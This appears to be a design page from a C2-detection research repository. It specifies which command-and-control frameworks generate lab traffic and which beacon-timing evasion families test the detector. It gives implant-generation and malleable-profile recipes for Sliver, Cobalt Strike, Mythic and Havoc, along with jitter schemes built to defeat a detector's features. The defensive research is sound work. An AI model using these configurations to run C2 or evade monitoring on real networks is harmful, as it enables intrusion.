# Framework matrix

Which real C2 frameworks are collected, how each family is configured, and what
each configuration is supposed to prove about the detector.

The rule for this whole page: a framework is collected to test the detector, not to
tick a box. If a framework cannot produce a configuration that differs meaningfully
from another one already covered, it does not go in the matrix.

## Required coverage

| Framework | Version pinned | Transport | Families produced | Why it is here |
|-----------|----------------|-----------|-------------------|----------------|
| Sliver | 1.6.x | mTLS, HTTPS, DNS | rigid, uniform_jitter, framework_default | The default open source choice. mTLS is the case the detector has never seen. |
| Cobalt Strike | 4.10 | HTTPS, DNS | framework_default, framework_malleable, anti_mad | Commercial baseline, malleable profiles are the real-world evasion. |
| Mythic | 3.x (Apollo) | HTTPS, WebSocket | uniform_jitter, payload_mimicry | Different agent architecture, proves the model is not keyed on one beacon shape. |
| Havoc | 0.7.x | HTTPS, SMB | rigid, rotation | Demon agent, cheap to run, adds a distinct TLS profile. |
| custom (`dataset/c2/beacon.py`) | this repo | HTTPS, HTTP | all eight adversarial families | Full control of the timing distribution, which is what makes the MAD-target family possible at all. |

Minimum for the acceptance gate: **4 frameworks** and **8 families**. Sliver,
Cobalt Strike, Mythic and custom are the four. Havoc is a bonus if lab time allows.

## What each family is for

| Family | Configuration | Attack on the detector | Expected honest outcome |
|--------|---------------|------------------------|-------------------------|
| rigid | fixed 60 s, 0 percent jitter | none, this is the easy case | must be caught, otherwise the model is broken |
| uniform_jitter | 60 s, 20 percent uniform | ordinary commercial default | caught at moderate recall |
| anti_mad | jitter solved so `iat_mad_ratio` reaches 0.35 while the median stays at 60 s | inverts the model's top feature | recall drops, and that drop must be reported |
| rotation | five destinations, three beacons each | fragments flows below `min_bursts` | per-flow windowing fails, process-level aggregation catches it |
| chaff | decoy connection every fourth beacon | inflates process aggregates | partially caught, destination entropy rises |
| diurnal | business hours only, 120 s, 30 percent gaussian | removes the 24/7 assumption | caught during the active window, absent outside |
| payload_mimicry | sizes drawn from a benign histogram | neutralises size features | caught on cadence alone or not at all |
| random_sleep | sleep uniform in 0.25x to 3x | no cadence signal left | the honest limit. Expected near-zero recall at low FP budget. |

`random_sleep` is in the corpus on purpose. A model that reports high recall on it is
either leaking or lying, and having the family present makes that checkable.

## Configuration recipes

### Sliver

```
# server
sliver-server

# mTLS implant, beacon mode, 60 s with 20 percent jitter
generate --mtls 10.10.10.10:8888 --os windows --arch amd64 --save /srv/payloads/s1.exe
mtls --lport 8888
# in the session
beacon
sleep 60 20
```

Sliver notes:

- `beacon` converts an interactive session into a beacon. Recording the configured
  interval is mandatory, because Sliver applies jitter server side and the manifest
  is the only record of the intended value.
- Sliver's TLS ClientHello comes from Go's crypto/tls. Its JA4 differs from a
  browser, which is a real signal the model may learn. Record it, do not suppress it.
- Do not use `--skip-symbols` or packing. The dataset is about cadence, not evasion
  of static analysis.

### Cobalt Strike

```
# team server
./teamserver 10.10.20.10 <password> /srv/profiles/malleable.profile

# aggressor
set sleeptime "60000";
set jitter "20";
set useragent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36";
http-get {
    set uri "/updates/check";
    client { header "Host" "cdn.telemetry.example"; }
}
http-post {
    set uri "/updates/report";
    client { header "Host" "cdn.telemetry.example"; }
}
```

Cobalt Strike notes:

- Two profile classes are collected. `framework_default` uses the stock profile.
  `framework_malleable` uses a profile that sets realistic URIs, a browser user
  agent and a real-looking Host header.
- `set sleeptime` is in milliseconds. Convert to seconds in the manifest.
- JA3/JA4 spoofing profiles are out of scope for v2. They belong in the next round,
  after the cadence model has an honest baseline.

### Mythic

```
./mythic-cli start
# Apollo payload, HTTPS profile, callback 60 s, jitter 15 percent
./mythic-cli payload build -a Apollo -c http -o windows
# in the callback
sleep 60
jitter 15
```

Mythic notes:

- Apollo's HTTP profile uses a WebSocket for the interactive channel in some
  builds. Record the actual transport in the manifest, not the intended one.
- Mythic's YAML profile makes the beacon interval explicit, which is convenient for
  the manifest.

### Havoc

```
./havoc server --profile ./profiles/havoc.yaotl -v
# Demon agent, HTTPS, sleep 45, jitter 25
```

Havoc notes:

- Demon's default sleep is high. Set it explicitly and record it.
- Havoc supports SMB pivoting. SMB sessions are not collected because the detector
  models outbound TCP to remote endpoints, and an SMB pivot to a lab host would be
  attributed to the pivot host, not the implant.

### Custom beacon

`dataset/c2/beacon.py` is the only framework that can produce the MAD-target and
random-sleep families, because it solves the jitter distribution analytically
instead of guessing.

```
python dataset/c2/c2_server.py --bind 10.10.10.10 --port 8443 --tls \
    --log dataset/work/c2_arrivals.ndjson
python dataset/c2/beacon.py --profile dataset/c2/profiles/fam3_anti_mad.json \
    --duration 3600 --manifest dataset/work/manifests/fam3-01.json --i-own-this-lab
```

Safety properties, enforced in code and covered by tests:

- destinations must be IP literals in loopback or RFC1918, there is no override;
- `--i-own-this-lab` is required before a packet is sent;
- the listener refuses a bind address outside loopback and RFC1918.

## Recording requirements

Every C2 session manifest must contain, under `c2`:

- `framework`, `framework_version`, `family`, `profile_name`
- `sleep_base_s` in **seconds**, `jitter_pct` in **percent**
- `transport` as actually observed, not as intended
- `destination_mode` (`direct_ip`, `domain`, `cdn_fronted`, `domain_fronted`)
- `tls_fingerprint_mode` (`library_default`, `mimic_browser`, `none`)

If any of these is missing, the session cannot support a per-family recall claim and
`dataset/collect/ingest_session.py` refuses it.

## What is explicitly out of scope for v2

| Technique | Why it is deferred |
|-----------|--------------------|
| Domain fronting through a real CDN | requires cloud credentials and produces traffic to a third party |
| Legitimate cloud C2 (Slack, Dropbox, Graph API) | needs real tenant accounts, and the resulting traffic is genuinely ambiguous. It belongs in a separate study. |
| JA3/JA4 spoofing mimics | needs a custom TLS stack, not a config change |
| Sleep obfuscation with memory encryption (Ekko, Foliage) | affects memory forensics, not network cadence |
| SMB and named-pipe pivoting | not visible as outbound TCP on the implant host |

Stating these limits is part of the deliverable. A detector that claims to catch
domain fronting without domain fronting data is a marketing claim, not a measurement.
